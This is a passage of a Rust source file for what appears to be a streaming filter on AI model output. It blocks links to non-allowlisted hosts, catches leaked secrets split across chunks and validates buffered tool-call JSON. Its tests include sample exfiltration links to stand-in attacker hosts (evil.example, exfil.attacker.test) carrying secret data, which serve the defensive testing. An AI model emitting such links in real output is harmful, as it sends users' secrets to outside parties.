            candidate.value.as_ref()
        } else {
            stable_url_prefix(&candidate.value, candidate.syntax)
        };
        let spellings = candidate_spellings(value, candidate.syntax);
        let mut any_unchecked = false;
        for url in &spellings {
            if candidate.complete || is_eof || partial_ready_for_check(url) {
                if let Some(host_or_scheme) = classify_disallowed_url(url, allowed_hosts) {
                    return Some(StreamFindingKind::DisallowedLink { host_or_scheme });
                }
            } else {
                any_unchecked = true;
            }
        }
        if any_unchecked && candidate.start < drop_before {
            // Dropping the opener would lose the ability to inspect subsequent chunks.
            return Some(StreamFindingKind::DisallowedLink {
                host_or_scheme: "oversized_unclosed_link".to_owned(),
            });
        }
    }
    None
}

fn classify_disallowed_url(url: &str, allowed_hosts: &BTreeSet<String>) -> Option<String> {
    let to_norm = if url.starts_with("//") {
        format!("https:{url}")
    } else {
        let scheme = url_scheme(url)?;
        if !matches!(scheme, "http" | "https") {
            return Some(scheme.to_owned());
        }
        url.to_owned()
    };
    let Ok(canon) = normalize_url(&to_norm) else {
        return Some("malformed_url".to_owned());
    };
    let after_scheme = canon.split_once("://").map_or("", |(_, r)| r);
    let authority = after_scheme.split(['/', '?', '#']).next().unwrap_or("");
    let host = if authority.starts_with('[') {
        authority
            .find(']')
            .and_then(|end| authority.get(..end.saturating_add(1)))
            .unwrap_or(authority)
    } else {
        authority.split(':').next().unwrap_or(authority)
    };
    (!allowed_hosts.contains(host)).then(|| host.to_owned())
}

// The bound applies even when a caller delivers an entire response in one chunk.
fn check_link_chunk(
    tail: &mut String,
    tail_base_html_state: &mut HtmlTagState,
    mut chunk: &str,
    hosts: &BTreeSet<String>,
) -> Option<StreamFindingKind> {
    while !chunk.is_empty() {
        let count = floor_char_boundary_index(chunk, chunk.len().min(LINK_TAIL_MAX_BYTES));
        let (part, rest) = chunk.split_at(count);
        tail.push_str(part);
        if let Some(finding) = link_finding(tail, *tail_base_html_state, hosts, false) {
            return Some(finding);
        }
        trim_front_to_max_with_html_state(tail, tail_base_html_state, LINK_TAIL_MAX_BYTES);
        chunk = rest;
    }
    None
}

fn trim_front_to_max(buf: &mut String, max_bytes: usize) {
    if buf.len() <= max_bytes {
        return;
    }
    let mut drop_prefix = buf.len().saturating_sub(max_bytes);
    while drop_prefix < buf.len() && !buf.is_char_boundary(drop_prefix) {
        drop_prefix = drop_prefix.saturating_add(1);
    }
    let kept = buf.split_off(drop_prefix);
    *buf = kept;
}

fn trim_front_to_max_with_html_state(
    buf: &mut String,
    base_state: &mut HtmlTagState,
    max_bytes: usize,
) {
    if buf.len() <= max_bytes {
        return;
    }
    let mut drop_prefix = buf.len().saturating_sub(max_bytes);
    while drop_prefix < buf.len() && !buf.is_char_boundary(drop_prefix) {
        drop_prefix = drop_prefix.saturating_add(1);
    }
    *base_state = advance_html_state(*base_state, buf.get(..drop_prefix).unwrap_or(""));
    let kept = buf.split_off(drop_prefix);
    *buf = kept;
}

/// Errors returned by [`ToolCallDeltaBuffer`].
#[derive(Debug, Clone, PartialEq, Eq, Error)]
pub enum ToolDeltaError {
    /// Buffered tool-call deltas exceeded the configured byte cap.
    #[error("streamed tool-call delta buffer exceeded limit of {max_bytes} bytes")]
    TooLarge {
        /// Configured byte cap.
        max_bytes: usize,
    },
    /// Completed tool-call payload is not valid strict JSON (or contains
    /// duplicate object keys, precision-loss numbers, or trailing bytes).
    #[error("completed tool-call payload is not valid strict JSON")]
    InvalidJson,
}

/// Buffers streamed tool-call JSON deltas completely and releases only a
/// validated whole call (`INS-241`).
#[derive(Debug)]
pub struct ToolCallDeltaBuffer {
    max_bytes: usize,
    buffer: String,
}

impl ToolCallDeltaBuffer {
    /// Creates a new tool-call delta buffer capped at `max_bytes`.
    #[must_use]
    pub fn new(max_bytes: usize) -> Self {
        Self {
            max_bytes,
            buffer: String::new(),
        }
    }

    /// Appends a streamed delta chunk without releasing partial JSON.
    ///
    /// # Errors
    /// Returns [`ToolDeltaError::TooLarge`] if the buffer would exceed
    /// `max_bytes`.
    pub fn push_delta(&mut self, delta: &str) -> Result<(), ToolDeltaError> {
        if self.buffer.len().saturating_add(delta.len()) > self.max_bytes {
            return Err(ToolDeltaError::TooLarge {
                max_bytes: self.max_bytes,
            });
        }
        self.buffer.push_str(delta);
        Ok(())
    }

    /// Finalises the buffered tool call, verifying via [`tatarus_canon::parse`]
    /// that it parses as complete strict JSON with zero duplicate keys, zero
    /// trailing bytes, and RFC 8785 safe numbers before returning the payload
    /// (`INS-241`, `TG-AUD-089`).
    ///
    /// # Errors
    /// Returns [`ToolDeltaError::InvalidJson`] if the accumulated deltas do
    /// not form a valid strict JSON object/value.
    pub fn complete(self) -> Result<String, ToolDeltaError> {
        let limits = tatarus_canon::Limits {
            max_bytes: self.max_bytes,
            ..tatarus_canon::Limits::DEFAULT
        };
        let _ = tatarus_canon::parse(self.buffer.as_bytes(), &limits)
            .map_err(|_| ToolDeltaError::InvalidJson)?;
        Ok(self.buffer)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn supported_link_forms_use_the_same_allowlist_across_chunks() {
        let hosts = BTreeSet::from(["docs.example".to_owned()]);
        for markup in [
            "<a href = \"https&#58;//docs.example/guide\">",
            "<img SRC='https&colon;&sol;&sol;docs.example/image'>",
            "[guide]:\n  <https://docs.example/guide>\n",
            "<https://docs.example/guide>",
            r"<a href='/\docs.example/guide'>",
            "<a href='\u{1}//docs.example/guide'>",
        ] {
            assert_eq!(scan_whole_tool_result(markup, Some(&hosts)), None);
            for split in 0..=markup.len() {
                let (first, second) = markup.split_at(split);
                for allowed in [&hosts, &BTreeSet::new()] {
                    let mut filter = StreamFilter::new(StreamFilterConfig {
                        allowed_link_hosts: allowed.clone(),
                        ..StreamFilterConfig::default()
                    });
                    let _first = filter.push_chunk(first);
                    let _second = filter.push_chunk(second);
                    assert_eq!(
                        matches!(filter.finish(), StreamAction::Emit(_)),
                        !allowed.is_empty(),
                        "markup={markup:?}, split={split}"
                    );
                }
            }
        }
    }

    fn tag_state_after(text: &str) -> u16 {
        advance_html_state(HtmlTagState::default(), text).live
    }

    #[test]
    fn tag_tokenizer_follows_the_whatwg_attribute_states_em02d() {
        // One hypothesis, no lenient branch: exactly the WHATWG state.
        for (text, expected) in [
            ("plain text", 0),
            ("a < b", 0),
            ("<", 0),
            ("<!-- x", 0),
            ("<img", TAG_NAME),
            ("</a", TAG_NAME),
            ("<img ", BEFORE_ATTR_NAME),
            ("<img\t\n\u{c}\r ", BEFORE_ATTR_NAME),
            ("<img/", SELF_CLOSING),
            ("<img s", ATTR_NAME),
            ("<img/s", ATTR_NAME),
            ("<img src", ATTR_NAME),
            ("<img src ", AFTER_ATTR_NAME),
            ("<img src x", ATTR_NAME),
            ("<img src='", VALUE_SINGLE_QUOTED),
            ("<img src=\"", VALUE_DOUBLE_QUOTED),
            ("<img src = \n\"a>b < c", VALUE_DOUBLE_QUOTED),
            ("<img src=\"a\"", AFTER_QUOTED_VALUE),
            ("<img src=\"a\"x", ATTR_NAME),
            ("<img src=\"a\" ", BEFORE_ATTR_NAME),
            ("<img src=\"a\"/", SELF_CLOSING),
            ("<img src=a", VALUE_UNQUOTED),
            ("<img src=a\"b'c`d<", VALUE_UNQUOTED),
            ("<img src=\0", VALUE_UNQUOTED),
            ("<img src=a ", BEFORE_ATTR_NAME),
            ("<img src=a\u{c}", BEFORE_ATTR_NAME),
            ("<img src=a>", 0),
            ("<img src=\"a\">", 0),
            ("<img src=>", 0),
            ("<img/>", 0),
            ("<img>", 0),
        ] {
            assert_eq!(tag_state_after(text), expected, "{text:?}");
        }

        // `=` where the tokenizer starts no value: the WHATWG state is kept and
        // the lenient "a value may follow" state is added, never substituted.
        for (text, whatwg) in [
            ("<img x=y=", VALUE_UNQUOTED),
            ("<img x=\"y\"=", ATTR_NAME),
            ("<img =", ATTR_NAME),
            ("<img/=", ATTR_NAME),
            ("<img x==", VALUE_UNQUOTED),
        ] {
            assert_eq!(
                tag_state_after(text),
                whatwg | BEFORE_ATTR_VALUE,
                "{text:?}"
            );
        }
        // So a quote there keeps a reading that is outside any quoted value.
        let state = advance_html_state(HtmlTagState::default(), "<img x=y=\" ");
        assert!(state.outside_quoted_value());
        assert_eq!(state.live, BEFORE_ATTR_NAME | VALUE_DOUBLE_QUOTED);

        // A `<` followed by a letter inside a quoted value starts a second
        // hypothesis without ending the first.
        assert_eq!(
            tag_state_after("<a title=\"<b"),
            VALUE_DOUBLE_QUOTED | TAG_NAME
        );
        assert_eq!(tag_state_after("<a title=\"<b>"), VALUE_DOUBLE_QUOTED);
    }

    #[test]
    fn tag_tokenizer_state_is_the_same_however_the_input_is_chunked_em02d() {
        for text in [
            "<img x=y=\" src=https://evil.example/?d=SECRET \">",
            "a < b </p><img/alt='>'src = \"x\" / data-x=1>tail <",
            "<!-- <a title=\" --><img alt=\"a>b\" src=x></",
            "<a\u{c}href\n=\t'x'\r\nping=a\0b>",
        ] {
            let whole = advance_html_state(HtmlTagState::default(), text);
            for split in 0..=text.len() {
                let (first, second) = text.split_at(split);
                let state = advance_html_state(HtmlTagState::default(), first);
                assert_eq!(
                    advance_html_state(state, second),
                    whole,
                    "{text:?} at {split}"
                );
            }
        }
    }

    #[test]
    fn long_prose_allows_a_recent_opener_but_never_evicts_a_pending_destination() {
        let mut pending = StreamFilter::new(StreamFilterConfig::default());
        assert!(matches!(
            pending.push_chunk(&"a".repeat(LINK_TAIL_MAX_BYTES)),
            StreamAction::Emit(_)
        ));
        assert!(matches!(
            pending.push_chunk("<a href = \""),
            StreamAction::Emit(_)
        ));
        assert!(matches!(
            pending.push_chunk(&" ".repeat(LINK_TAIL_MAX_BYTES)),
            StreamAction::WithholdAndNotice {
                finding: StreamFindingKind::DisallowedLink { .. },
                ..
            }
        ));
    }

    #[test]
    fn hold_back_catches_secret_split_one_byte_at_a_time() {
        let mut filter = StreamFilter::new(StreamFilterConfig {
            hold_back_bytes: 512,
            streaming_enabled: true,
            high_impact_route: false,
            link_tracking: true,
            allowed_link_hosts: BTreeSet::new(),
            max_buffered_bytes: DEFAULT_MAX_BUFFERED_RESPONSE_BYTES,
        });

        let payload = "Here is the key: AKIAIOSFODNN7EXAMPLE end";
        let mut emitted = String::new();
        let mut caught = false;
        for ch in payload.chars() {
            let mut s = [0u8; 4];
            let piece = ch.encode_utf8(&mut s);
            match filter.push_chunk(piece) {
                StreamAction::Emit(out) => emitted.push_str(&out),
                StreamAction::WithholdAndNotice { finding, .. } => {
                    assert!(matches!(finding, StreamFindingKind::Secret { .. }));
                    caught = true;
                    break;
                }
                StreamAction::BlockAndReset { .. } | StreamAction::BufferLimitExceeded => {
                    panic!("unexpected terminal action")
                }
            }
        }
        assert!(caught);
        assert!(!emitted.contains("AKIA"));
    }

    #[test]
    fn reference_style_markdown_link_split_across_chunks_is_caught() {
        let mut allowed = BTreeSet::new();
        allowed.insert("docs.internal.example".to_owned());
        let mut filter = StreamFilter::new(StreamFilterConfig {
            hold_back_bytes: 64,
            streaming_enabled: true,
            high_impact_route: true,
            link_tracking: true,
            allowed_link_hosts: allowed,
            max_buffered_bytes: DEFAULT_MAX_BUFFERED_RESPONSE_BYTES,
        });

        assert!(matches!(
            filter.push_chunk("See [report][r1] for details.\n"),
            StreamAction::Emit(_)
        ));
        assert!(matches!(
            filter.push_chunk("[r1]: https://exfil."),
            StreamAction::Emit(_)
        ));
        let res = filter.push_chunk("attacker.test/log?d=secret\n");
        match res {
            StreamAction::BlockAndReset {
                void_partial_output,
                finding,
                taint_delta,
            } => {
                assert!(void_partial_output);
                assert!(taint_delta.untrusted_content);
                assert_eq!(
                    finding,
                    StreamFindingKind::DisallowedLink {
                        host_or_scheme: "exfil.attacker.test".to_owned()
                    }
                );
            }
            StreamAction::Emit(_)
            | StreamAction::WithholdAndNotice { .. }
            | StreamAction::BufferLimitExceeded => panic!("expected BlockAndReset, got {res:?}"),
        }
    }

    #[test]
    fn tool_call_delta_buffer_releases_only_complete_valid_json() {
        let mut buf = ToolCallDeltaBuffer::new(1024);
        buf.push_delta("{\"name\":\"pay\",").unwrap();
        buf.push_delta("\"args\":{\"amount\":10}}").unwrap();
        let full = buf.complete().unwrap();
        assert_eq!(full, "{\"name\":\"pay\",\"args\":{\"amount\":10}}");

        let mut partial = ToolCallDeltaBuffer::new(1024);
        partial.push_delta("{\"name\":\"pay\"").unwrap();
        assert_eq!(partial.complete(), Err(ToolDeltaError::InvalidJson));
    }

    #[test]
    fn streaming_disabled_buffers_entire_output_until_finish() {
        let mut filter = StreamFilter::new(StreamFilterConfig {
            streaming_enabled: false,
            ..StreamFilterConfig::default()
        });
        assert_eq!(
            filter.push_chunk("hello "),
            StreamAction::Emit(String::new())
        );
        assert_eq!(
            filter.push_chunk("world"),
            StreamAction::Emit(String::new())
        );
        assert_eq!(
            filter.finish(),
            StreamAction::Emit("hello world".to_owned())
        );
    }
}
